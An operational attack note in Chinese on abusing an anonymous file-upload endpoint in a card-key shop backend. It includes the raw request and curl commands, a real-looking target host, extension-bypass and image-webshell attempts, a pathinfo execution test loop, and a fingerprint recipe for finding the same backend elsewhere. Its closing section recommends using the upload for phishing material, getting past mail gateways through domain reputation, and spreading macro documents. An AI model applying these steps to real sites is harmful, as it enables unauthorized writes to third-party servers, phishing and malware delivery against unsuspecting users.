# shopApi /shopApi/upload/file 匿名上传（白名单无 PHP 家族，无 webshell）

## 结论

- 匿名可写、公开可读，是一个稳定的**盲上传 + 同域静态托管**原语。
- **不可 getshell**（三重封堵，均已实测）：
  1. 扩展名白名单无 PHP 家族，且取 filename **最后一个点段**，存储名永远不可能以 `.php` 结尾；
  2. 扩展名/图片结构有校验（存在针对 `<?php` 的字符串检查），图片马会被拦或降级为图片；
  3. 落地目录 `/upload` 由静态服务器（nginx）直出，**追加 pathinfo 不触发 PHP**，ThinkPHP 完全没机会解析。
- 影响面：可信域上的图片/文档托管、钓鱼素材（尤其是图片内嵌 URL/二维码）、把文件塞进白名单域躲避网关；不含代码执行。

## 前置

- 无。无需 Cookie、Token、账号，也无需先调用任何初始化接口；服务器返回的 Set-Cookie(PHPSESSID) 非必需。
- 只需要目标存在 `/shopApi/upload/file`（自研卡密/发卡店铺后端，通常可从 `/<shop>/` 前台 JS 里看到 `Ne.post("/shopApi/upload/file", …)`）。
- 需要能出网到目标；国内目标常需经 CN 代理。

## 请求

```http
POST /shopApi/upload/file HTTP/1.1
Host: <host>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="x.png"
Content-Type: image/png

<真实 PNG 二进制>
--X--
```

等价的 curl：

```bash
# 经代理
curl -k -sS -x http://<proxy>:<port> -D - \
  -F "file=@x.gif;type=image/gif" \
  "https://<host>/shopApi/upload/file"

# 直连
curl -k -sS --noproxy '*' -D - \
  -F "file=@x.gif;type=image/gif" \
  "https://<host>/shopApi/upload/file"
```

实测回显：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"code":1,"msg":"文件上传成功！","time":1793740013,"data":{"url":"https://ys.oopb.cn/upload/7d/f6e7b0942746870a279b149bddbd74.gif"}}
```

## 落地规则

- 落点：`/upload/<内容MD5前2位>/<内容MD5余30位>.<ext>`
  - 文件名是**内容的 MD5**（32 位 16 进制），前级目录即该 MD5 前 2 位，其余 30 位为文件名主体。
  - 同一份字节重复上传得到同一 URL —— 是内容寻址去重，不是失败，也不是覆盖。**存储可控（字节任意），但文件名不可控。**
- 扩展名取 filename **最后一个点段**并按白名单校验：`t.php.gif` → `.gif`（通过）、`t.gif.php` → `.php`（拒绝）。大小写不敏感（`t.php.giF` 也通过）。判扩展名只看回显 URL，别看自己的原始意图。

## 判据

成立（三条都要）：

1. HTTP 200 且 `code:1`、`data.url` 形如 `/upload/<2hex>/<30hex>.<ext>`；
2. 无 Cookie 直接 GET `data.url` → 200（再用随机同形路径做 404 对照，排除软 404）；
3. 响应体字节与上传内容一致（Content-Type 为对应静态类型）。

失败看 `code:0` + `msg`，常见几种见下。

## 扩展名矩阵（实测，2026-11-03）

| 输入 filename | 结果 |
|---|---|
| `t.php.gif` / `t.php.giF` / `t.php.jpg` | **通过**，落地 `.gif`/`.jpg` |
| `t.rar` / `t.doc` / `t.xls` / `t.mp4` | 通过 |
| `t.gif.php` / `t.php` / `t.php7` / `t.phtml` | 拒绝：`文件类型受限，请在后台配置规则！` |
| `t.svg` / `t.zip` / `t.webp` / `t.bmp` / `t.txt` / `t.html` | 拒绝：同上 |
| `t.php.` / `t.php..` / `t.php5.`（尾点） | `文件后缀异常，请重新上传文件！` |

- 后缀只取最后点段 ⇒ 想落 `.php` 必须让 `.php` 成为最后一段，而它恰好在白名单外，形成死结。
- `svg`/`html`/`txt` 不在白名单，所以**也没有 SVG/HTML 同源 XSS 那条路**。
- 白名单由后台配置（报错文案已提示），换站可能有增减；以实际回显为准。

## 内容校验

- 图片会做魔数/结构/尺寸检查：
  - 只有 8 字节魔数 + 200 个 `0x00` → `读取图片的尺寸失败！`；
  - 合法 **PNG** 尾部追加 `<?php echo "PWNED".(7*7); ?>` → `图片未通过安全检查！`；
  - 但**真 GIF/JPEG 尾部拼接 PHP 代码可通过校验**（校验对 JPEG/GIF 宽松），只是仍以 `.gif`/`.jpg` 存盘；
  - 同一合法 PNG 尾部追加 `<?=` 或普通文本 `hello` → 放行，尾部字节原样保留可取回。
- 即：存在针对 `<?php` 的字符串黑名单 + 真实图片结构校验，图片马能存但不当脚本跑。

## 执行验证（决定性负结论）

对已落地的 gif 做 pathinfo 矩阵，全部 404：

```bash
for p in "x.php" "1.php" "index.php" "x" "x.php?s=1"; do
  curl -k -sS -o /dev/null -w "%{http_code} %{size_download}\n" \
    "https://<host>/upload/2d/006eef9d9fa4a1b1d5773de38635dd.gif/$p"
done
# → 404 3686 / 404 3686 / 404 3686 / 404 3686 / 404 3686
# 响应体为 ThinkPHP 404 页 <title>请求无效</title>
curl -k -sS -o /dev/null -w "%{http_code} %{size_download}\n" \
  "https://<host>/upload/2d/006eef9d9fa4a1b1d5773de38635dd.gif"
# → 200 74 image/gif（裸文件本身正常）
```

结论：静态服务器直接服务 `/upload`，**不转发给 PHP/ThinkPHP**，`/upload/xxx.gif/x.php` 这类 ThinkPHP 经典 pathinfo 解析姿势在本站完全无效。

## 常见失败原因

1. 直接传 `t.php` / `t.gif.php` → `文件类型受限`（取最后一段后缀且白名单无 PHP）。
2. 传"图片马"想蒙过校验 → `图片未通过安全检查`（PNG 头对但夹 `<?php`）。
3. 传只有魔数没有尺寸的假图 → `读取图片的尺寸失败！`。
4. 截断/多余点号（`t.php.`）→ `文件后缀异常，请重新上传文件！`。
5. 字段名不是 `file`（如 `upload`、`image`）→ 空响应/失败。
6. 用相同字节反复传，看到同一个 URL 以为没写进去 → 其实是内容 MD5 去重。
7. 按 `filename=t.php.gif` 以为能执行，或去试 `…….gif/x.php` → 落地是 `.gif`，且 `/upload` 不解析。

## 利用姿势（在限制内）

- 在业务主域上托管图片/文档，做钓鱼落地页素材（图片内嵌二维码/短链），借域信誉绕过邮件与网关。
- 作为外链图床/附件仓库，配合 `xls/doc` 投放宏文档或诱导文档。
- 探测目标上传面时，把它当"匿名写权限存在"的证据；拿到同站其它后台/解析配置后再评估组合（例如同域若另有解析 `.gif` 的入口可平移）。

## 同款指纹速判

目标响应形如 `{"code":1,"msg":"文件上传成功！","data":{"url":"https://<host>/upload/<2hex>/<32hex>.<ext>"}}` 即同款。命中后 3 个包内即可判定：传 gif → 传 `t.gif.php` → GET `.gif/x.php`。三条走完就可以收尾，不要再去试双写、`%00`、`.user.ini`、伪协议。